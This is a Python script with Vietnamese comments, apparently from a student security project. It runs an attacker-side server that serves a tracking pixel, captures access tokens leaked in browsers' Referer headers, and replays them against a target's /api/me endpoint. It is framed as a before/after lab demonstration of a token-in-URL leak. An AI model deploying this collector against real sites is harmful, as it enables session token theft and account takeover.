"""KB3a — máy thu thập Referer phía tấn công (chạy trên Kali, docs/scenarios.md, docs/token-design.md §8).

Vai trò trong kịch bản: trang nạn nhân /kb3a/ tải một ảnh từ máy này. Ở Before (TOKEN_IN_URL=on,
Referrer-Policy: unsafe-url) trình duyệt gửi NGUYÊN URL nạn nhân — kèm ?access_token= — trong header
Referer. Script in Referer nhận được, tách token, và (tùy chọn) phát lại vào GET /api/me để CHỨNG MINH
token dùng được. Ở After token không lọt vào Referer nên không có gì để phát lại.

Chỉ dùng trong lab của đồ án (mạng cô lập, tài khoản tự tạo). Chỉ thư viện chuẩn, không cài gì thêm.

    python3 kb3a_collector.py --port 8443 --cert kali.crt --key kali.key \
            --target https://192.168.50.30 --insecure
    # rồi mở trên máy nạn nhân: https://192.168.50.30/kb3a/?access_token=<token của nạn nhân>

LƯU Ý mixed-content: trang nạn nhân là HTTPS, nên ảnh mồi cũng phải HTTPS, nếu không trình duyệt chặn
request (và không rò Referer). Dùng --cert/--key để collector chạy HTTPS; máy nạn nhân phải tin cert này
(import, hoặc trình duyệt chạy với bỏ qua lỗi cert trong lab). Không có cert thì chạy HTTP (chỉ tiện khi
mở trực tiếp bằng công cụ, không qua trang HTTPS).

Test cục bộ trên máy dev (một máy, stack Docker ở https://localhost), tái dùng cert tự ký của app:
    python3 kb3a_collector.py --port 9443 --cert deploy/nginx/certs/server.crt \
            --key deploy/nginx/certs/server.key --target https://localhost --insecure
    # mở: https://localhost/kb3a/?access_token=<token>&collector=https://127.0.0.1:9443/p.png
"""

import argparse
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# PNG 1×1 trong suốt: ảnh "mồi" trả cho trình duyệt nạn nhân.
PIXEL = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4"
    "890000000d49444154789c6360000002000154a24f5f0000000049454e44ae426082"
)


def extract_token(referer: str) -> str | None:
    query = urllib.parse.urlsplit(referer).query
    return urllib.parse.parse_qs(query).get("access_token", [None])[0]


def replay(target: str, token: str, insecure: bool) -> str:
    """Phát lại token vào GET /api/me để chứng minh nó dùng được (Bearer, kịch bản KB3a = DPOP off)."""
    ctx = ssl._create_unverified_context() if insecure else None
    req = urllib.request.Request(f"{target}/api/me", headers={"Authorization": f"Bearer {token}"})
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return f"GET /api/me -> {resp.status} {resp.read(400).decode('utf-8', 'replace')}"
    except urllib.error.HTTPError as exc:
        return f"GET /api/me -> {exc.code} (token không dùng được — có thể đang ở After)"
    except OSError as exc:
        return f"GET /api/me lỗi kết nối: {exc}"


class Handler(BaseHTTPRequestHandler):
    target: str = ""
    insecure: bool = False

    def do_GET(self) -> None:
        referer = self.headers.get("Referer", "")
        print(f"\n[+] {self.client_address[0]} tải {self.path}")
        print(f"    Referer: {referer or '(trống — không rò rỉ)'}")
        token = extract_token(referer)
        if token:
            masked = token[:12] + "…" + token[-6:] if len(token) > 24 else token
            print(f"    >>> LẤY ĐƯỢC access_token: {masked}")
            if self.target:
                print(f"    {replay(self.target, token, self.insecure)}")
        self.send_response(200)
        self.send_header("Content-Type", "image/png")
        self.send_header("Content-Length", str(len(PIXEL)))
        self.end_headers()
        self.wfile.write(PIXEL)

    def log_message(self, *args: object) -> None:  # tắt log mặc định, đã in ở trên
        pass


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB3a collector (lab đồ án).")
    parser.add_argument("--port", type=int, default=8443)
    parser.add_argument("--target", default="", help="https://<Web Server> để phát lại token; bỏ trống thì chỉ in Referer")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua kiểm cert tự ký của lab khi phát lại")
    parser.add_argument("--cert", help="cert PEM cho HTTPS (tránh mixed-content); thiếu thì chạy HTTP")
    parser.add_argument("--key", help="khóa riêng PEM đi kèm --cert")
    args = parser.parse_args(argv)

    Handler.target = args.target.rstrip("/")
    Handler.insecure = args.insecure
    server = ThreadingHTTPServer(("0.0.0.0", args.port), Handler)
    scheme = "http"
    if args.cert and args.key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
        scheme = "https"
    print(f"KB3a collector nghe ở {scheme}://0.0.0.0:{args.port}" + (f", phát lại token vào {Handler.target}" if Handler.target else ""))
    print("Ctrl+C để dừng.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nDừng.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
